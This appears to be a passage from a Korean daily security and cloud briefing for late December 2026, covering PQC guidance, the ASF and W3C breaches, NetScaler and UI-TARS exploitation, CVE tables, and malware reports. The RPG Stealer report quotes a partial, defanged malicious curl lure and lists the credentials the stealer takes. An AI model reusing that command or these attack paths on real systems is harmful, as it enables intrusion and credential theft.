  - **수단:** KEP-3157 **watch list GA**(방어적 DeepCopy 제거·watch cache 스트리밍·인덱스 필터 초기 이벤트·storage watch WithPrevKV 해제), Server-Side Apply의 **managedFields 문자열 인터닝**(Protobuf watch 메모리 -30%·mutating 요청 -15%), KEP-5958(클라이언트·인포머가 managedFields fetch를 옵트아웃), 선언적 검증의 zero-copy unsafe 변환(-10%), CEL ObjectVal 수정(ValidatingAdmissionPolicy 할당 -20%). 새 벤치 하네스 `BenchmarkRequestCost`(132개 JSON/Protobuf 시나리오, PerfDash) 대중.
  - **안정성:** 쓰기 TXN 충돌 시 watch cache의 이미 디코드된 오브젝트를 읽어 재시도(충돌 캐시 서빙), 직접 etcd list 폴백·강제 watcher 종료 등 **계단식 열화** 경로 제거 — 정체 시 처리량이 절반으로 떨어져 외부 트래픽이 2~3배 줄 때까지 회복되지 않던 문제.
  - [추론] "할당을 줄여 처리량을 늘린다"는 이번 릴리스의 성격은 벤치마크 하네스를 커뮤니티에 남긴 데 있습니다. 다음 버전의 회귀를 PR 단위로 잡을 수 있는 기준선이 생겼습니다.
- **GKE 릴리스 노트 — December 30, 2026 (2026-R56)** [[44]](#ref-44): Rapid **1.34.13-gke.1571000·1.35.12-gke.1210000·1.36.8-gke.1290000·1.37.4-gke.1361000·1.38.0-gke.6695000**, Regular **1.34.13-gke.1419000·1.35.12-gke.1052000·1.36.8-gke.1088000·1.37.4-gke.1117000**, Extended 1.32.13-gke.3618000·1.33.13-gke.2914000, **Stable 신규 없음**. 노드 버전도 갱신. 롤아웃은 zone별로 수일 소요.
- **CNCF 12-30 Member Post** [[76]](#ref-76): **"Pull once, serve every replica: faster vLLM model loading with MatrixHub"** — Yiting Jiang(DaoCloud, MatrixHub maintainer).
  - **MatrixHub** = **CNCF Sandbox** 오픈소스 자가호스팅 모델 레지스트리, **Hugging Face Hub API 호환**. vLLM·SGLang·`hf download/upload`는 **`HF_ENDPOINT`만** 내부 MatrixHub로 바꾸면 저장소 이름 그대로 동작. 첫 요청에 업스트림에서 받아 캐시, 이후 모든 GPU 노드는 내부 네트워크에서 읽음(70B 모델 가중치 130GB 초과 — 노드마다 공개 허브에서 받으면 클러스터 출력 대역폭 포화).
  - 배포: 단일 호스트 Docker Compose(SQLite 기본, 버전 `v0.2.0`, 콘솔 3001, 기본 `admin/changeme` — 즉시 변경) 또는 Kubernetes **Helm 차트**(NodePort 30001). **프록시 프로젝트**(예: Qwen)를 공개로 두면 추론 노드가 자격증명 없이 pull, 사설 프로젝트는 액세스 토큰·로봇 계정. 프로젝트 단위 격리·역할·토큰 관리, 인터넷 없는 환경은 `hf`/Git으로 수동 반입 후 동일 경로 사용.
  - [추론] 어제의 "공유 MCP 메모리 on K8s"와 같은 날 CNCF 연속 기고가 **자기호스팅 추론 클러스터의 시작 병목**을 가리킵니다. 공개 허브를 내부 캐시로 가리는 이 한 줄(`HF_ENDPOINT`)이 에어갭·규제 환경에서 가장 값싼 개선입니다.

## 4. 보안 (USG PQC 후속 성명 · ASF Syncope 침해 · W3C Nu.Validator 침해 · NetScaler 94세션 · UI-TARS 공격 · UniFi 10결함 · P7·RPG Stealer · KEV 1,882 · NVD 71 CRITICAL)

**ODNI·ONCD·NSA·CISA·NIST — "USG Follow-Up Joint Statement on Post-Quantum Cryptography" (2026-12-30)** [사실·정부 성명] [[1]](#ref-1) [[2]](#ref-2) [[3]](#ref-3) [[4]](#ref-4) [[5]](#ref-5) [[77]](#ref-77) [[78]](#ref-78) [[79]](#ref-79)

- **문장:** "최근 공동성명에서 밝힌 대로, 미국 정부는 **미국 프론티어 SI 랩의 수학적 발견**이 일부 전통 공개키 암호에 위험을 드러내는 새로운 발견을 밝혀냈다고 판단했다. 우리 평가는 변하지 않았고, 이 PQC 전환 촉구는 **더 큰 긴급성과 우선순위**로 다뤄져야 한다." — **12-02 공동성명의 후속**으로 민간에 우선 전환 알고리즘 지침을 제공.
- **명시된 알고리즘 4종:**
  1. **DSA**(Digital Signature Algorithm)
  2. **폐기된 Diffie-Hellman 그룹**(예: IKE groups 22, 23, 24)
  3. **타원곡선 페어링 기반 암호**
  4. **P-384 또는 P-521이 아닌 소수체 타원곡선 기반 암호**(예: **ECDH P-256, ECDSA P-256, Ed25519**)
- **우선순위:** **DSA·폐기 DH·페어링은 가장 취약 → 즉시 완화**(승인된 암호로 설정·업데이트, 노출을 없애는 보완 통제, 추가 보호 계층). **타원곡선 암호는 NSA CSA·NIST·CISA 지침에 따라 신속 전환.** 자산 우선순위는 알고리즘 취약성·시스템 가치에 더해 **장기 기밀성 위험·신뢰 기반(인증·인증서) 키·인터넷 노출 여부·전환 소요 시간**을 고려. 국가안보시스템은 **CNSA 2.0**(구현 전까지 CNSA 1.0).
- **배경 타임라인(앞선 보도):** 12-02 ONCD·NSA·CISA 공동성명(즉각적·광범위 위협은 아니지만 전환 가속), 12-05 **Anthropic·OpenAI 공동성명** — "미공개 모델 테스트 중 각각 약점을 발견, 알고리즘의 수학적 기반 문제이며 NIST PQC 표준에는 영향 없음, 방법과 정확한 발견 시점은 공개하지 않음, 자사 PQC 전환을 **2027년 상반기**로 앞당김(핵심 시스템은 더 이르게)". 2026-06 트럼프 행정명령 **EO 14412**("Securing the Nation Against Advanced Cryptographic Attacks").
- **BleepingComputer 정리(12-30):** 성명은 약점의 내용·공격 실용성·악용 여부를 설명하지 않았고 **RSA는 언급하지 않음**. P-256은 다수 TLS·디지털 인증서, Ed25519는 SSH 키·소프트웨어 서명에 광범위. Google은 **2027-03-15부터 Chrome Root Store 체인에서 ECDSA P-256 CA 인증서 차단**(12-02 기준 미만료 신뢰 인증서의 약 25%가 P-256 CA지만 99% 이상이 기한 전 만료 예정, 로컬 사설 PKI는 제외).
- **반응:** Hacker News 88점(12-30 22:10 UTC), NIST CSRC "Cryptographic Algorithm Transitions" 프로젝트 페이지 78점. [미확인: 약점의 수학적 세부, 어느 알고리즘이 어느 수준으로 약해졌는지, RSA 포함 여부, 실용 공격 비용, NIST의 폐기 일정 문서]
- [추론] 12-02에는 "전환 가속"이라는 방향만 있었고, 오늘 처음으로 **"P-256·Ed25519를 교체 대상으로 적었다"**는 점이 새 정보입니다. 어제 브리핑의 국내 블로그(AWS, 12-30)도 같은 날 "256비트 타원곡선 자산 식별 → ML-KEM·ML-DSA" 전환 가이드를 냈습니다. 실무 기준선은 "인터넷 노출 TLS·SSH·코드 서명 인증서 목록을 뽑아 두는 것"부터입니다.

**Apache Software Foundation — 공개 Syncope 데모 경유 침해 (12-08 발견, 12-21 공지, 12-30 보도)** [사실·재단 공지] [[6]](#ref-6) [[7]](#ref-7) [[8]](#ref-8) [[9]](#ref-9) [[10]](#ref-10)

- **무엇:** 12-08 ASF 내부 인프라 일부에 무단 접근. 조사 결과 침입 경로는 **공개 Apache Syncope 데모 인스턴스** — 방문객에게 테스트용 **관리자 자격증명**을 제공했고, Syncope가 **기본 포함**하는 ConnId CMD 커넥터 번들이 관리자에게 **서버 OS 명령 실행**을 허용(**CVE-2026-149407**, CWE-653 improper isolation, CISA-ADP CVSS 3.1 **7.2**; 높은 권한을 이미 가진 공격자를 가정한 점수).
- **영향:** ASF 공지 표현 — "접근은 일부 내부 시스템과 백업, 그곳에 저장된 자격증명을 포함했다". 자격증명 교체, 데모 오프라인, 사용된 접근 경로 폐쇄. "**어떤 ASF 프로젝트의 소스 코드나 릴리스도 영향받지 않았다고 믿는다**". 영향 프로젝트·당사자에 연락. [미확인: 접근 시작 시점·기간, 데모에서 내부로 넘어간 방법, 데이터 복사 여부, 주체]
- **Syncope 수정:** **4.1.5·4.2.0**(12-18)에서 CMD 번들 제거 + **24개 결함** 수정. 3.0.x(3.0.0-M0~3.0.16)·4.0.x(4.0.0-M0~4.0.9)는 자체 수정판이 없어 4.1.5/4.2.0으로 이동, 4.1.x(4.1.0-M0~4.1.4)는 업그레이드. **모든 버전에서 업그레이드 후에도 bundles 디렉터리에 CMD JAR이 없는지 확인·삭제하고 Core 인스턴스 재시작.** CSA Labs: CISA-ADP SSVC exploitation이 12-21 시점 "none"으로 남아 있었다는 점을 지적.
- [추론] 데모에 관리자 권한을 주는 것은 기능 시연에 합리적이지만, 그 데모가 **실제 인프라와 같은 네트워크·자격증명 저장소에 닿아 있으면** 방어선이 사라집니다. "데모는 격리된 곳에서, 기본 번들은 최소로"가 이번 사례의 교훈입니다.

**W3C — 12-19~20 침해 (Nu Html Checker CVE-2026-161211, 12-21 공지)** [사실·조직 공지] [[11]](#ref-11) [[12]](#ref-12) [[13]](#ref-13) [[14]](#ref-14) [[15]](#ref-15)

- **경로:** 12-19 공개 웹서비스 **Nu HTML Checker**(HTML validator)의 결함(**GHSA-h42g-x9f9-rgvr / CVE-2026-161211**, CVSS 9.8)으로 서버에서 명령 실행 → **이후 32시간** 동안 주워 담은 SSH 키·시스템 비밀번호(형상관리·백업 시스템 자격증명 포함)로 내부 시스템·형상관리·소스 저장소까지 **읽기 권한**. 12-20 "우리가 만들지 않은 액세스 토큰" 경보로 탐지, 당일 차단(16:40 UTC 이후 활동 없음).
- **노출 가정:** W3C 계정 비밀번호(해시) 디렉터리 — 전 계정 비밀번호 재설정 완료, 내부 DB(회원·참여자 기록), 직원·이사진 메일 일부 복사·열람, 내부 문서·지원 티켓(회원 전용·이사회 문서 일부), 내부 저장소 소스·설정, 서버 간 보안 통신 자격증명. **공격자는 메일에서 결제·은행·암호화폐 용어를 검색** — 금전 동기 시사. W3C 규격·공개 문서 변경 정황 없음.
- **서비스:** HTML validator 및 CSS Validator·i18n Checker·Feed/RDF/Link validator 오프라인. **12-26 소규모 2차 침해** 발견으로 출판 도구·자동 출판·pubrules checker·labs.w3.org 도구 등 추가 비활성화(12-28 상태 페이지). 계획: 인터넷 콘텐츠 처리 서비스 격리, 백업·형상관리 강화, 전용 시크릿 매니저, 분 단위 경보.
- **결함 상세(GHSA):** checker 서비스의 `schema`/`preset` 파라미터가 임의 스키마 URL(`data:` 포함)을 받아 컴파일 → **Schematron → XSLT → 번들 Saxon 9.1의 반사 Java 확장**(`java.lang.Runtime.exec()`) 허용, `unparsed-text()`로 로컬 파일 읽기. **26.12.22**에서 시작 시 사전 로드 스키마만 허용("Only built-in schemas are supported"), jing에서 Schematron 제거, Saxon 미번들. Maven Central 월 릴리스 제한으로 `nu.validator:validator` 아티팩트 미게시 — `vnu.jar` GitHub 릴리스 사용 또는 프록시에서 `schema`/`preset` 차단(POST multipart 포함).
- **CISA:** 12-28 NVD 등재(CVSS 9.8), 12-29 KEV 등재, **2027-01-01 마감**, forensic triage. 같은 날 KEV 4건(아래)은 W3C 침해에 쓰인 **Nu.Validator**를 포함.
- [추론] 32시간, 단일 공개 서비스 → 내부 전체 읽기. 원인은 결함 자체보다 **"인터넷 콘텐츠를 처리하는 서비스가 내부 네트워크·장기 자격증명과 같은 곳에 있었다"**는 구조입니다. 어제 glibc·QEMU·커널이 경계였듯, 오늘은 공개 도구 하나가 경계였습니다.

**Citrix NetScaler CVE-2026-19490 대규모 악용 — SOCRadar (12-29 보고)** [사실·연구팀 재구성] [[16]](#ref-16) [[17]](#ref-17)

- **무엇:** 12-24 06:45 UTC 시작, **69개국 9,337대** NetScaler 스캔 → **98대 취약** → 06:48 전수 익스플로잇, **94대(92개 고유 IP)가 8초 안에 NSC_AAAC 세션 쿠키 발급**. 07:03 러시아어 보고서 저장 — **18분**. 결함은 **SAML 로그인 처리의 RelayState**(`/cgi/samlauth`) — 디코드 값이 `ctx=`로 시작하고 길이가 특정 조건일 때 로그인 완료 사용자용 코드에 도달해 세션 발급(공개 연구·익스플로잇 사용). Citrix 수정 8-19(악용 시점까지 127일), CISA KEV 9-9.
- **이후:** 81대 StoreFront 페이지 접근(앱 실행·유출 증거 없음), 13대 403(대부분 9대 clientless VPN 전환), 6대에 **CVE-2026-88771** 로그 주입 root 시도(로그인 실패 이름에 스크립트 청크 심기, 6시간 959회 시도 중 948회 수용 — 재구성 페이로드가 셸 문법 오류로 실행 안 됨·콜백 없음), **CVE-2026-88772** DTLS 크래시로 1대가 3번 무응답(중간 신뢰도), clientless VPN 9대 중 **2대 외부 릴레이 성공 표시**(응답 파일 없어 미검증). 취약 비율 상위 홍콩 11.4%·대만 7.4%(전체 1%), 독일은 대상 2,326대·취약 19대로 최다.
- **AI 에이전트 관여?(중간 신뢰도):** 18분의 속도, "나에게 보내진 익스플로잇을 언급하는" 보고서 문구, 생성 코드 흔적. 실패 양상(깨진 페이로드로 6시간, 열린 작업 디렉터리)도 무감독 공격 자동화와 일관.
- **권고:** 최소 빌드 **14.1-73.64 / 13.1-64.43**(FIPS·NDcPP 별도), SVM 별도. **업그레이드 후에도 활성 세션 전수 종료**, `defaultAuthorizationAction` DENY 확인, 관리 인터페이스 인터넷 노출 제거. 12-10 CTX697390 이후 최신 공지 확인.
- [추론] "세션을 가져왔다"는 것은 root가 아니어도 VPN·가상 데스크톱의 문을 열 수 있다는 뜻입니다. 패치는 새 세션을 막지만 이미 발급된 쿠키는 따로 끊어야 합니다.

**ByteDance UI-TARS CVE-2026-81735 — 실제 공격 관측, npm 미패치** [사실·연구팀 발표] [[18]](#ref-18) [[19]](#ref-19) [[20]](#ref-20)

- **CVE-2026-81735(CVSS 10.0)**: HTTP 모드 MCP 서버의 `startServer.ts`가 `host || '::'`로 **전 인터페이스 바인딩**(문서·도움말은 localhost라고 적음), 인증 미들웨어 훅은 있지만 서버가 쓰지 않음 → `run_command`/`run_script`에 **인증 없이 단일 HTTP 요청**으로 명령 실행(`uid=0(root)` 재현). 파일시스템 서버는 허용 폴더 내 읽기·쓰기, 브라우저 서버도 같은 라이브러리.
- **패치 누락:** 잘못된 기본값은 2025-06-24 커밋 7bbc77b6 도입 → Pluto Security 2026-06-08 비공개 보고 → 7-01 PR #1918로 `127.0.0.1` 복원(GitHub 머지만) → **npm 미배포**(mcp-http-server 1.2.4 2025-07-21, @agent-infra/mcp-server-commands·filesystem 1.2.29 2025-12-15; 버전 번호도 그대로) → **11-09 저장소 아카이브**. 12-28 `@latest` 설치 시 여전히 취약.
- **악용·규모:** VulnCheck 8-27 CVE 게시·9-25 익스플로잇 공개 → KEV 데이터베이스 등재(공개 추적 12-26, canary 관측), **CISA KEV에는 미등재**(12-23 기준). 8-27~12-26 npm 다운로드 commands 11,481·filesystem 12,721·mcp-http-server 86,603(최근 주 3,469건 중 2,758건이 취약 버전).
- **2차 결함 GHSA-h392-jwjc-v348(9.6)**: localhost만 들어도 **DNS 리바인딩**으로 명령 실행 — Host 헤더 검증 없음, Origin 거부 없음(Chrome 159·Firefox 162 기본 설정에서 사설망 페이지 경유 성공, 공개 웹사이트는 차단). 확장 프로그램은 차단을 우회.
- **대응:** **stdio로 전환**(`--port`/`--host` 제거) 또는 `--host 127.0.0.1`(+DNS 리바인딩·확장은 여전히 위험) → 자체 Host·Origin 검증 → 제거·격리. 노출 이력 있으면 자식 프로세스 확인·SSH 키·클라우드 자격증명·토큰 회전.

**Ubiquiti UniFi OS — 결함 10건 패치 (12-30)** [사실] [[21]](#ref-21)

| CVE | CVSS | 내용 |
| --- | --- | --- |
| CVE-2026-162355 | 9.6 | 경로 외부 제어 — 네트워크 접근+저권한으로 민감정보 획득 → 외부 디렉터리 사용자 계정 무단 변경 |
| CVE-2026-162356 | 9.6 | 인가 누락 — 동일 결과 |
| CVE-2026-162357 | 9.0 | 세션 격리 — 네트워크 접근으로 인증 우회·호스트 무단 접근 |
| CVE-2026-162358 | 7.8 | 소유권 할당 오류 — 로컬 저권한 → 호스트 권한 상승 |
| CVE-2026-162359·162360·162361 | 7.1 | 인가 누락 — 계정·디렉터리 설정 변경, 복원 작업 |

- 수정: Cloud Key·NVR·ENVR·NAS·ENAS·Dream Machine **6.1.13+**. 연구자 William Berthier·Rafael Cardoso Lino(Dague Offensive), @mrea-st, Le Nguyen Khang, bugbunny.ai.
- [추론] NVD 12-30 CRITICAL 중 UniFi OS 9.6 두 건은 이미 등재돼 있었으므로, 12-30은 "패치 공개" 날입니다. 홈랩·소규모 사무실에서 Dream Machine·Cloud Key 펌웨어를 확인할 자리입니다.

**CISA KEV 1,882건(+8, 2026-12-30) · NVD 12-30 514건(≥9.0 71건)** [사실] [[22]](#ref-22) [[23]](#ref-23) [[14]](#ref-14)

- **KEV**: `catalogVersion 2026.12.30`, **1,882건**(전일 1,874 +8), `dateReleased 2026-12-30T15:51:05Z`.

| CVE | 제품 | 내용 | 마감 |
| --- | --- | --- | --- |
| **CVE-2026-107105** | Trellix HX Console | 대체 경로 인증 우회 — 무인증 원격 | 2027-01-02 |
| **CVE-2026-13403** | Trellix HX Console | 무인증 PDF 생성 엔드포인트 SSRF | 2027-01-02 |
| **CVE-2026-107101** | Trellix HX Console | Host 헤더 검증 오류 — 스푸핑 인증 우회 | 2027-01-02 |
| **CVE-2026-149566** | Broadcom VMware vCenter | sendmail 워크플로 OS 명령 주입 — 관리자 권한 | 2027-01-02 |
| **CVE-2026-94182** | PaperCut NG/MF | Release Station XML-RPC 약한 인증 → 토큰 획득 | 2027-01-02 |
| **CVE-2026-160616** | PaperCut NG/MF | 외부 API 접근 제어 세분성 부족 — 비권한 사용자 설정 변경 | 2027-01-13 |
| **CVE-2026-160618** | PaperCut MF | 파일명 경로 제어 — Application Server 계정 권한 위치 쓰기 | 2027-01-13 |
| **CVE-2026-160619** | PaperCut MF | 신뢰할 수 없는 데이터 역직렬화 → 코드 실행 | 2027-01-02 |

- 12-29 추가 4건(Nu.Validator CVE-2026-161211·pluginsGLPI CVE-2026-52728·GLPI CVE-2020-15175·CAREL CVE-2026-149358)은 마감 2027-01-01, forensic triage. SecurityWeek 12-30: Movable Type CVE-2026-139968(9.3)·SonicWall SMA 1000 CVE-2026-152654(9.8)·Rocket RTE Web CVE-2026-155261(6.9→7.0)까지 **7건**이 "즉시 패치" 대상, 3건은 12-31 마감, SonicWall·Six Apart는 forensic triage. **W3C 사건의 실행 경로**가 Nu.Validator였고, 12-19 코드 실행 후 내부 이동·자격증명·키로 다수 서버·형상관리·소스 저장소 접근했다고 재확인.
- **NVD 12-30**: 514건, **CVSS ≥9.0 71건**. 주요 CRITICAL:

| CVE | 제품 | 내용 | CVSS |
| --- | --- | --- | --- |
| CVE-2026-161581 | Mercury B360G 1.0.5 | `uhttpdSetPassword`(Dms Web 관리 데몬) 취약 | **10.0** |
| CVE-2026-159389 | ShortPixel Image Optimizer | 코드 생성 제어 실패 → 원격 코드 포함 | 9.9 |
| CVE-2026-162631 | eProsima Fast DDS <2.6.13·2.14.8·3.2.6·3.6.3 | 무인증 원격 송신자 취약 | 9.8 |
| CVE-2026-162399 | resource-agents(redis·Valkey, Pacemaker) | INFO 응답 처리 무결성 문제 | 9.8 |
| CVE-2026-160458 | Cinc Server oc-id 14.14.1~15.x<15.10.136 | 비밀번호 재설정 링크를 **공개 소스의 고정 기본 키**로 서명 | 9.8 |
| CVE-2026-160443·160434·160322·160305·160261·110272 외 | Perl Mojolicious <9.56 | HEAD 응답 메모리 버퍼링·경로 미이스케이프·TLS 핸드셰이크 무제한·청크 절단 누락·프록시 자격증명 누출 등 다수 | 9.8·9.3·9.1 |
| CVE-2026-160019·159730·159722·158502·157155 등 | WordPress 플러그인(WooCommerce Invoices·AutomatorWP·Hungarian Pickup Points 등) | 신뢰할 수 없는 데이터 역직렬화 / 권한 상승 | 9.8 |
| CVE-2026-162355·162356 | Ubiquiti UniFi OS | 위 표 참고 | 9.6 |
| **CVE-2026-160460** | **Langfuse** | **데이터셋 편집 권한 인증 사용자가 field mapping·데이터셋 스키마로 공유 worker에서 코드 실행 → 같은 배포의 다른 프로젝트·조직 데이터 노출** | **9.4** |
| CVE-2026-71999 | Robustel M1200 <5.3.7 | `/weblogin` OS 명령 주입 — 무인증 root | 9.3 |
| CVE-2026-162663 | Aralez <0.96.2 | ForwardAuth `X-Forwarded-Uri` 오설정 | 9.3 |
| CVE-2026-162644 | eProsima Fast DDS | 무인증 송신자 | 9.3 |
| CVE-2026-162585 | Ycode <1.45.11 | 역할 없는 Supabase 계정에 designer 권한 | 9.3 |
| CVE-2026-162577 | Youtube-dl-REST | `/y2b/subtitle` 로케일 검증 주석 처리 → OS 명령 주입 | 9.3 |
| CVE-2026-162574 | Craftplan <0.6.2 | 무제한 role 인자로 관리자 계정 생성 | 9.3 |
| CVE-2026-162566 | openDCIM 20.01~<26.02 | `login_ldap.php` 기본 LDAP_Debug_Password 수용 | 9.3 |
| CVE-2026-162487·162484 | COPA-DATA zenon | ZENON_2022 SQL Server 기본 자격증명·STRATONRT TCP 1200 경로 탈출 | 9.3 |
| CVE-2026-162432 | Nessie <0.110.2 | 인증 우회 — 정규화 전 경로로 anonymous 경로 매칭 | 9.3 |
| CVE-2026-162435 | Pangolin <1.29.0 | `isPathAllowed()` `..;` 경로 우회 → 인증 우회 | 9.2 |
| CVE-2026-160789 | dibi(Perl) | `Translator::cb()` SQL 주입 | 9.2 |
| CVE-2026-82030 | Invoice Ninja ≤5.14.3 | OAuth 로그인 2FA 우회 | 9.1 |

- 그 밖: Vantiva SBG10 9.3, SUCHAI Flight Software 9.3×2, Mercury MAC1200R 9.3, Star Micronics TSP100 9.3, Alchemy Phraseanet 9.3, CodeFever TOTP 재설정 예측 9.3, RUGGEDCOM 9.1, ZKTeco DL-852Q28B-LP 9.2, WordPress SQL 주입 다수 9.3.
- [추론] 오늘 CRITICAL의 중심은 **WordPress 플러그인·Perl Mojolicious·소규모 자가호스팅 도구**입니다. 그중 **Langfuse 9.4**는 "같은 worker를 쓰는 다른 조직 데이터까지" 노출된다는 점에서 멀티테넌트 LLM 관측 서비스의 전형적 위험(12번 섹션 참고)입니다.

**iVerify — iPhone 스틸러 'P7', 브랜드 로고 픽셀에 C2 목록 숨김 (12-29 보고, 12-30 보도)** [사실·연구팀 보고] [[25]](#ref-25) [[26]](#ref-26)

- **방식:** 최신 P7은 서버 주소 대신 **25개 암호화된 버킷 주소**를 들고, 무작위로 하나를 골라 **512×512 PNG**(나이키·페이스북·텔레그램 스와이프·로고)를 내려받아 각 픽셀 RGB 최하위 비트에서 데이터를 이어 붙임 → 복호화하면 **만료일·업로드(C2) 서버 목록·키트 배포 도메인**. 고객(채널)마다 별도 키. 만료일은 코드에서 읽어 쓰지 않음(이미 만료된 이미지도 동작).
- **규모:** 12월 말 **90개국 이상 수천 대** 감염 iPhone이 이 서버들로 데이터 전송(베트남·멕시코·필리핀·이집트·가나·스리랑카·프랑스·독일 등). 채널 **36개**(Report URI가 33개 추가 복호화), 업로드 서버 86개. 25개 버킷 중 21개가 아시아(홍콩·싱가포르·서울·베이징·청두·상하이)에서 2026-06-19 동시 등장, 11-18~20 미국·이탈리아·독일 추가. 12-26 현재 25개 버킷 이름 모두 공개 DNS 요청 상위 41,000위.
- **수집:** SpringBoard(홈 화면 프로세스) 안에서 실행되어 재부팅까지 유지, 명령 없이 수집 시작 — 키체인, 암호화폐 지갑(62개 앱 식별자), Apple Notes·지갑 앱 설치 시 사진 썸네일, **위챗 메시지 DB**, 위챗·왓츠앱·텔레그램 이미지, 설치 앱 목록. 버전 3.1.18·261112(지갑 앱 키로거 초당 5회 읽기 추가; 서버 주소 비어 있는 빌드는 전송 불가). 배포는 가짜 동영상 사이트의 iOS 익스플로잇 키트(**DarkSword** 파생), 12-22 기준 최소 107개 사이트.
- **2차 체인:** iOS 13.7~17.2.1 구형은 **Coruna**(Google 2026-03 기술) 계열 별도 스틸러가 같은 업로드 서버로 전송 — 내부 이름(CorePayload·PLCoreHeartbeatMonitor)·iOS 범위·`sdkv` 헤더 일치(높은 신뢰도). 운영자는 중국 본토 기반 금전 동기로 중간 신뢰도, 특정 그룹 귀속 없음.
- **조치:** AWS 6개 버킷 비활성(北美·유럽 제거했지만 알리바바 6·텐센트 13개가 같은 이미지 보유, 12-28 상태까지 응답 없음). **iOS 27.3.1 / 18.7.13**, 구형은 **16.7.16 / 15.8.8**로 업데이트. 도메인·정확한 버킷 호스트 차단 + 06-19부터 DNS 로그 검색. "이미지 교체로 서버를 바꾸므로 차단만으로는 한 걸음 뒤" [[26]](#ref-26).

**Jamf Threat Labs — macOS 'RPG Stealer' (12-29)** [사실·연구팀 보고] [[27]](#ref-27) [[28]](#ref-28)

- **1단계:** ClickFix 유인 — Terminal에 붙여넣는 `curl -fsSk … 196.251.107[.]17:8443/d/…`(TLS 검증 무시·`disown`)로 **2.2MB 서명 로더** 다운로드. 서명은 **Developer ID: DRASA STUDIO LTD (HFB2HC2T4J)**, 식별자 `Chrome.Updater`, 인증서 유효 2026-12-07~2028-01-06(VT 첫 제출 12-18보다 11일 전), hardened runtime 없음·notarization 없음. Apple이 회수. `curl`은 quarantine 속성을 붙이지 않아 Gatekeeper 평가를 우회.
- **지속성:** `com.apple.systemservices.launcher` LaunchAgent(RunAtLoad·KeepAlive·ThrottleInterval 10) → 위장 `System Services.app`(Apple 스타일 번들 ID·설정 아이콘) 감시자가 `Chrome.Updater --daemon`을 되살림. 에이전트(2MB Obj-C 범용 바이너리)는 크론 `@reboot` 폴백도.
- **권한·수집:** macOS 27+에서 **Full Disk Access**를 요구하는 "Google Chrome needs a security update" 창을 직접 그려 시스템 설정의 FDA 패널을 열고, TCC.db 변경을 0.5초마다 감시해 `launchctl kickstart`로 재시작. 수집: Chromium·Firefox 쿠키·비번(Safe Storage 키), `login.keychain-db`·Data Protection 키체인(+로그인 암호 확인 후 `security dump-keychain -d`), 지갑 확장/앱(MetaMask·Phantom·Coinbase Wallet, Exodus·Ledger Live·Trezor Suite·Electrum), 1Password·Bitwarden·KeePassXC, Telegram·Signal·WhatsApp·Discord·Slack·iMessage, **`~/.ssh`·`~/.aws`·Azure·gcloud 토큰·Docker·Kubernetes config·`.env`·셸 히스토리·Claude Code·Codex·Gemini·Cursor·GitHub Copilot 자격증명**, Apple Notes·Safari·2FA 백업 코드·Desktop/Documents/Downloads.
- **사회공학 프롬프트 3종:** 로그인 암호("System Settings"), **실제 Chrome 실행 시점에 맞춘** "업데이트" 암호 요청(11개 언어), Ledger·Trezor 복구 문구 요청(각 앱 실행 시).
- **원격 제어:** C2는 인증서 피닝 + HMAC-SHA256 서명, WebSocket `/ws/shell`·`/ws/socks5`·`/ws/hvnc`. 셸·파일 전송(256MB)·SOCKS5·키로거 외 **HVNC** — Chrome/Firefox 프로필을 복제해 쿠키 주입·디버깅 포트로 띄워 화면 캡처와 입력 재생, **피해자 화면에 아무것도 띄우지 않고** 로그인 세션 사용.
- [추론] "스틸러가 RAT가 됐다"는 문장이 핵심입니다. 개발자 장비에서 **AI 코딩 도구 자격증명과 K8s config**을 수집 대상으로指名했습니다 — 코드 저장소를 노린 공격과 붙으면 공급망 사고로 번집니다.

**그 밖의 12-29~30 보안** [사실·보도] [[80]](#ref-80) [[81]](#ref-81) [[82]](#ref-82) [[83]](#ref-83) [[84]](#ref-84) [[85]](#ref-85) [[14]](#ref-14)

- **Coinbase — 크리스마스 Solana 입금 처리 결함, 기업 자금 $87.5M 유출(12-30 확인).** 빈 토큰 계정을 닫고 같은 주소를 공격자 지갑으로 다시 연 뒤 토큰 전송 — Coinbase 소프트웨어가 **소유권 변경을 확인하지 않고 주소 잔액만 대조**해 54개 계정에 가짜 입금 크레딧. 8분 내 경보, 34분 내 차단, $16.2M 가짜 입금 차단·$11M 출금 전 회수. 고객 자금·시스템 무단 접근 없음(연중 9월 30일 기준 현금성 자산 $8.6B의 약 1%). 패치·Solana 처리 일시정지 안전장치·Crypto-ISAC 공유.
- **Oscar Health — 3건 침해 8,103,237명.** 12월 12일경 제공자·브로커·회원 일부 계정 자격증명이 외부에서 유출돼 포털 로그인·회원 정보 다운로드에 사용(텍사스 1,584,789명). 비밀번호 재설정·12-23 통지 시작·무료 신원 모니터링.
- **ezTaxReturn — 2.6M명.** 12월 10일 침해(오리건·위스콘신 당국 게시, 위스콘신 12-21 공지) — 성명·SSN·W-2 임금·소득·세금 서류. 침해 경로·실제 반출 여부 불명, 범죄단체 주장 없음.
- **Wyoming — 12월 넷째 주(메릴랜드·미주리·캔자스에 이어) 사이버 비상사태(12-28 서명).** 12월 4건: 12-08경 주 정부 금융 벤더 CGI 데이터센터 이상으로 재무 운영 중단, 12-09 대규모 악용(CrowdStrike 통보), 12-20·12-25 웹서버·앱 취약점 악용. 주 CIO는 최근 두 건의 속도·정교함을 **AI 사용 증거**로 지목, 공격자는 암호화 키를 노렸고, 개인정보 유출은 주로 성탄절 침해와 연결. 주 방위군 5명·CISA 지원, 25개 주 이상 유사 공격.
- **Princess Cruises 피싱(12-27~)** — 실제 예약 데이터(성명·예약번호·항차일·선실·인원·정확한 금액)를 담고 **princesscruises.com 도메인에서 발송**(SPF·DKIM·DMARC 통과, 유효 DKIM 서명) → `princesscruises-booking[.]com` 결제 정보 탈취. 회사 인증 메일 인프라 접근 가능성. 4월 약 600만 명 침해와 연관 여부 불명.
- **Unit 42 — 가짜 IT 지원 캠페인, 80분에 43.8GB 유출.** SynkLoader 변종(11-20~12-10 관측): 외부 채팅·음성 통화로 원격 지원 도구·`DefenderUpdate.bat`(포터블 Python, `nn.py` pythonw.exe)·`FactAuth`(wmbupd.msi, Sepolia 스마트컨트랙트에서 C2 주소 조회) 실행 → **AzCopy**로 2019년 이후 28종 확장자 파일을 Azure 스토리지로 업로드. 한 조직서 3회 침해 확인, 다른 2곳은 C2 접촉만.

## 5. CSP (AWS 12-29 WorkSpaces IAM 역할 · GCP 12-29 Firestore 태그·SAP 커넥터 2.16 · Azure 신규 없음)

